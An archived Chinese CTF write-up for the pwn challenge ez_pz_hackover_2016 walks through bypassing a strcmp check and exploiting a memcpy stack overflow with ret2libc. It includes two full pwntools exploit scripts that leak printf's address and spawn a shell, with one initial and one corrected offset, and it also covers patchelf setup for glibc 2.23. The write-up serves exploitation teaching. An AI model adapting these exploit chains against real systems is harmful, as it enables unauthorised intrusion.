---
title: ez_pz_hackover_2016
author: L1nk
blog_name: Ocarina of Time
blog_url: https://li1nk3.github.io/
source_url: https://li1nk3.github.io/2025/02/27/ez_pz_hackover_2016
published_at: '2025-02-26'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags:
- ret2libc
- strcmp绕过
- patchelf
- stack overflow
summary: patchelf使用
license: 版权归原作者所有
content_hash: sha256:5a3ae9e0cab591996f9f4b2c94c3db0377694e07f6f7c80c1f7e61b5824b5831
---

> **原文标题**：ez_pz_hackover_2016
> **作者 / 博客**：L1nk（[Ocarina of Time](https://li1nk3.github.io/)）
> **原文链接**：<https://li1nk3.github.io/2025/02/27/ez_pz_hackover_2016>
> **发布日期**：2025-02-26 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 0x01：前言

vc哥通过这题给我讲解了很多pwn题的细节，通过写这题的wp简单的记录一下，题目本身一个strcmp绕过+ret2libc

# 0x02：题目分析

check：

![图片](./images/01.webp)

没有NX？ida看看吧：

![图片](./images/02.webp)

跟进`header()`:

![图片](./images/03.webp)

继续往下看：

![图片](./images/04.webp)

可以看到`fgets()`但是读取的长度不足以溢出，继续往下看，发现有个`vuln`函数，跟进：

![图片](./images/05.webp)

发现`memcpy()`且第三个参数很大，可以溢出，那么我们要构造的payload就是先绕过`chall()`函数里面的`strcmp()`，最后做个ret2libc：

```python
printf_got=elf.got['printf']
printf_plt=elf.plt['printf']
chall_addr=0x08048603

payload=b'crashme\x00'+b'a'*(0x32+4-8)+p32(printf_plt)+p32(chall_addr)+p32(printf_got)
debug()
sla('> ',payload)
```

这里的字符串偏移就先按ida中能看到的来, 实际上这里有个坑, 我们之后再回来看, 接下来就是老样子做ret2libc:

```python
ru('Welcome crashme!\n')
printf_addr=uu32(r(4))
leak('printf_addr')

libc_base=printf_addr-libc.sym['printf']
leak('libc_base')

system_addr,bin_sh_addr=get_sb()
payload=b'crashme\x00'+b'a'*(0x32+4-8)+p32(system_addr)+b'aaaa'+p32(bin_sh_addr)
```

完整exp:

```python
from pwn import *
from ctypes import *

context(log_level = 'debug', arch = 'i386', os = 'linux')
elf=ELF('/mnt/c/Users/Z2023/Desktop/ez_pz_hackover_2016')
libc=ELF('/mnt/c/Users/Z2023/Desktop/libc-2.23.so')

choice = 0    #打远程时改成1
if choice:
    port=25377
    buuctf='node5.buuoj.cn'
    polar='1.95.36.136'
    p = remote(buuctf,port)     #打远程时修改ip和端口
else:
    p = process('/mnt/c/Users/Z2023/Desktop/ez_pz_hackover_2016')

s       = lambda data               :p.send(data)
sl      = lambda data               :p.sendline(data)
sa      = lambda x,data             :p.sendafter(x, data)
sla     = lambda x,data             :p.sendlineafter(x, data)
r       = lambda num=4096           :p.recv(num)
rl      = lambda num=4096           :p.recvline(num)
ru      = lambda x                  :p.recvuntil(x)
itr     = lambda                    :p.interactive()
uu32    = lambda data               :u32(data.ljust(4,b'\x00'))
uu64    = lambda data               :u64(data.ljust(8,b'\x00'))
uru64   = lambda                    :uu64(ru('\x7f')[-6:])
leak    = lambda name               :log.success('{} = {}'.format(name, hex(eval(name))))
libc_os   = lambda x                :libc_base + x
libc_sym  = lambda x                :libc_os(libc.sym[x])
def get_sb():
    return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def debug(cmd=''):
        if choice==1:
                return
        gdb.attach(p,cmd)
        pause()

printf_got=elf.got['printf']
printf_plt=elf.plt['printf']
chall_addr=0x08048603

payload=b'crashme\x00'+b'a'*(0x32+4-8)+p32(printf_plt)+p32(chall_addr)+p32(printf_got)
debug()
sla('> ',payload)

ru('Welcome crashme!\n')
printf_addr=uu32(r(4))
leak('printf_addr')

libc_base=printf_addr-libc.sym['printf']
leak('libc_base')

system_addr,bin_sh_addr=get_sb()
payload=b'crashme\x00'+b'a'*(0x32+4-8)+p32(system_addr)+b'aaaa'+p32(bin_sh_addr)

sla('> ',payload)

itr()
```

乍一看貌似没问题, 但是一运行就打不通了, 这是为什么呢, 原来是笔者从来没有思考过patch这个问题, 一直以来本地都没有打成功过, 这里还是简单记录一下如何patch:

# 0x03: patchelf 使用

通常来说, 如果exp能打通的话, 我们可以通过泄露出来的`printf_got`的地址去找到程序依赖的libc版本, 但是buuctf非常好人直接给我们了, 所以我们还需要找到对应的ldd, 如何找:

```bash
strings libc-2.23.so | grep 'ubuntu'
```

看一下输出:

```bash
GNU C Library (Ubuntu GLIBC 2.23-0ubuntu11) stable release version 2.23, by Roland McGrath et al.
<https://bugs.launchpad.net/ubuntu/+source/glibc/+bugs>.
```

可以看到`(Ubuntu GLIBC 2.23-0ubuntu11)`, 现在去到glibc-all-in-one:

```bash
cd ~/glibc-all-in-one
```

然后:

```bash
cat list
```

![图片](./images/06.webp)

找到对应版本的glibc库`2.23-0ubuntu11.3_i386`, 使用以下命令来下载:

```bash
./down 2.23-0ubuntu11.3_i386
```

![图片](./images/07.webp)

笔者这里先前已经下载过了, 所以报错, 但问题不大, 对应的ldd文件会下载到`glibc-all-in-one`目录下的`libs`目录中

![图片](./images/08.webp)

接下来就是patch了, 回到程序所在目录, 使用一条命令替换路径:

```bash
# 用法
patchelf --set-interpreter 新ld文件路径 --set-rpath libc所在目录 程序名
```

题外话, 我们可以看一下`2.23-0ubuntu11.3_i386`里面有什么:

![图片](./images/09.webp)

原来我们需要的ld文件就在这里, libc应该也在这里
接下来则是 patch ,也就是:

```bash
patchelf --set-interpreter ~/glibc-all-in-one/libs/2.23-0ubuntu11.3_i386/ld-2.23.so --set-rpath /mnt/c/Users/Z2023/Desktop /mnt/c/Users/Z2023/Desktop/ez_pz_hackover_2016
```

这里的libc使用桌面的或者download下来的都可以, patch后使用`ldd`命令查看是否成功:

![图片](./images/10.webp)

可以看到libc和ldd都被替换成我们想要的了, 接下来就可以跑一下刚刚写好的exp

# 0x04: 偏移出错

顺便加上`debug()`看一下:

![图片](./images/11.webp)

可以看到出问题了, 一眼看过去貌似是a太多了? 导致直接覆盖掉ebp和ret了, 也就是说我们偏移出了问题, 这时我们要用cyclic来准确计算偏移:

```bash
cyclic 100
```

生成, 然后在fgets那里发送, 进入pwndbg查看出错地址:

![图片](./images/12.webp)

随后输入:

```bash
cyclic -l 0x61666161
```

即可得到正确的偏移:

![图片](./images/13.webp)

正确的偏移应该是18, 稍微修改一下exp:

```python
from pwn import *
from ctypes import *

context(log_level = 'debug', arch = 'i386', os = 'linux')
elf=ELF('/mnt/c/Users/Z2023/Desktop/ez_pz_hackover_2016')
libc=ELF('/mnt/c/Users/Z2023/Desktop/libc-2.23.so')

choice = 0    #打远程时改成1
if choice:
    port=25377
    buuctf='node5.buuoj.cn'
    polar='1.95.36.136'
    p = remote(buuctf,port)     #打远程时修改ip和端口
else:
    p = process('/mnt/c/Users/Z2023/Desktop/ez_pz_hackover_2016')

s       = lambda data               :p.send(data)
sl      = lambda data               :p.sendline(data)
sa      = lambda x,data             :p.sendafter(x, data)
sla     = lambda x,data             :p.sendlineafter(x, data)
r       = lambda num=4096           :p.recv(num)
rl      = lambda num=4096           :p.recvline(num)
ru      = lambda x                  :p.recvuntil(x)
itr     = lambda                    :p.interactive()
uu32    = lambda data               :u32(data.ljust(4,b'\x00'))
uu64    = lambda data               :u64(data.ljust(8,b'\x00'))
uru64   = lambda                    :uu64(ru('\x7f')[-6:])
leak    = lambda name               :log.success('{} = {}'.format(name, hex(eval(name))))
libc_os   = lambda x                :libc_base + x
libc_sym  = lambda x                :libc_os(libc.sym[x])
def get_sb():
    return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def debug(cmd=''):
        if choice==1:
                return
        gdb.attach(p,cmd)
        pause()

printf_got=elf.got['printf']
printf_plt=elf.plt['printf']
chall_addr=0x08048603

payload=b'crashme\x00'+b'a'*(18)+p32(printf_plt)+p32(chall_addr)+p32(printf_got)
debug()
sla('> ',payload)

ru('Welcome crashme!\n')
printf_addr=uu32(r(4))
leak('printf_addr')

libc_base=printf_addr-libc.sym['printf']
leak('libc_base')

system_addr,bin_sh_addr=get_sb()
payload=b'crashme\x00'+b'a'*(18)+p32(system_addr)+b'aaaa'+p32(bin_sh_addr)

sla('> ',payload)

itr()
```

尝试一下, 本地能通, 本题结束
